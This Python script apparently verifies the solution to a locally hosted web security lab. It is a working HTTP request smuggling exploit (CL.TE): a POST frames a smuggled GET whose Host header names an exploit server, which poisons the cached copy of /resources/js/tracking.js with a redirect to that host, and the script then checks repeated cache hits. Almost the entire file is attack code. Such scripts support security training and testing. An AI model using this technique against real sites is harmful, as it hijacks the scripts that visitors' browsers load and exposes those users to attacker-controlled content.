#!/usr/bin/env python3
"""
Verify: HTTP request smuggling (CL.TE) → web cache poisoning.

Mirrors the official solution:
  1. POST / with Content-Length (front-end frames by CL) + Transfer-Encoding:
     chunked (back-end frames by TE → dechunks at "0", so the rest of the
     body is a SMUGGLED request that the back-end executes next).
  2. The smuggled `GET /post/next?postId=3` carries Host: <exploit> → the
     back-end answers 302 Location: http://<exploit>/post?postId=4.
  3. Because the front-end consumes exactly ONE response per forwarded
     request, the 302 (produced for the smuggled request) is misassociated
     with the NEXT innocent request on the same back-end connection — here
     GET /resources/js/tracking.js — and CACHED under that URL.
  4. Repeating the clean GET keeps returning the poisoned 302 (X-Cache: hit).

This is a pure-socket script because we must control raw CL/TE framing.
"""
import socket

FRONT = ("127.0.0.1", 3300)
HOST_HEADER = "academy.lvh.me:3300"
EXPLOIT_HOST = "127.0.0.1:8893"


def send(raw: bytes) -> bytes:
    s = socket.create_connection(FRONT, timeout=8)
    s.sendall(raw)
    data = b""
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data


def build_smuggle_post() -> bytes:
    smuggled = (
        f"GET /post/next?postId=3 HTTP/1.1\r\n"
        f"Host: {EXPLOIT_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 10\r\n"
        f"\r\n"
        f"x=1"
    ).encode()
    body = b"0\r\n\r\n" + smuggled
    # CL must equal the ACTUAL body length (the front-end frames by CL).
    head = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {HOST_HEADER}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
    ).encode()
    return head + body


def summary(resp: bytes) -> str:
    head, _, rest = resp.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode()
    loc = ""
    for ln in head.split(b"\r\n"):
        if ln.lower().startswith(b"location:"):
            loc = ln.decode()
    cache = ""
    for ln in head.split(b"\r\n"):
        if ln.lower().startswith(b"x-cache:"):
            cache = ln.decode()
    return f"{status} | {loc} | {cache}"


def main():
    print(f"[1] smuggling POST:  Host={HOST_HEADER}  smuggled Host={EXPLOIT_HOST}")
    r1 = send(build_smuggle_post())
    print("    response:", summary(r1))

    print(f"[2] clean GET /resources/js/tracking.js (no headers)")
    r2 = send(
        b"GET /resources/js/tracking.js HTTP/1.1\r\n"
        + f"Host: {HOST_HEADER}\r\n".encode()
        + b"Connection: close\r\n\r\n"
    )
    s2 = summary(r2)
    print("    response:", s2)
    poisoned = ("302" in s2) and (EXPLOIT_HOST.encode() in r2)
    print("    -> poisoned redirect to exploit:", poisoned)

    print("[3] repeat clean GET 5x (cache should serve the poison every time)")
    ok = 0
    for i in range(5):
        r = send(
            b"GET /resources/js/tracking.js HTTP/1.1\r\n"
            + f"Host: {HOST_HEADER}\r\n".encode()
            + b"Connection: close\r\n\r\n"
        )
        s = summary(r)
        hit = "X-Cache: hit" in s
        loc_ok = f"http://{EXPLOIT_HOST}/post".encode() in r
        print(f"    #{i + 1}: {s}  hit={hit} loc_ok={loc_ok}")
        if hit and loc_ok:
            ok += 1
    print(f"    -> {ok}/5 repeats served the poisoned redirect")
    print("    RESULT:", "POISONED" if ok >= 3 else "NOT POISONED (retry the attack)")


if __name__ == "__main__":
    main()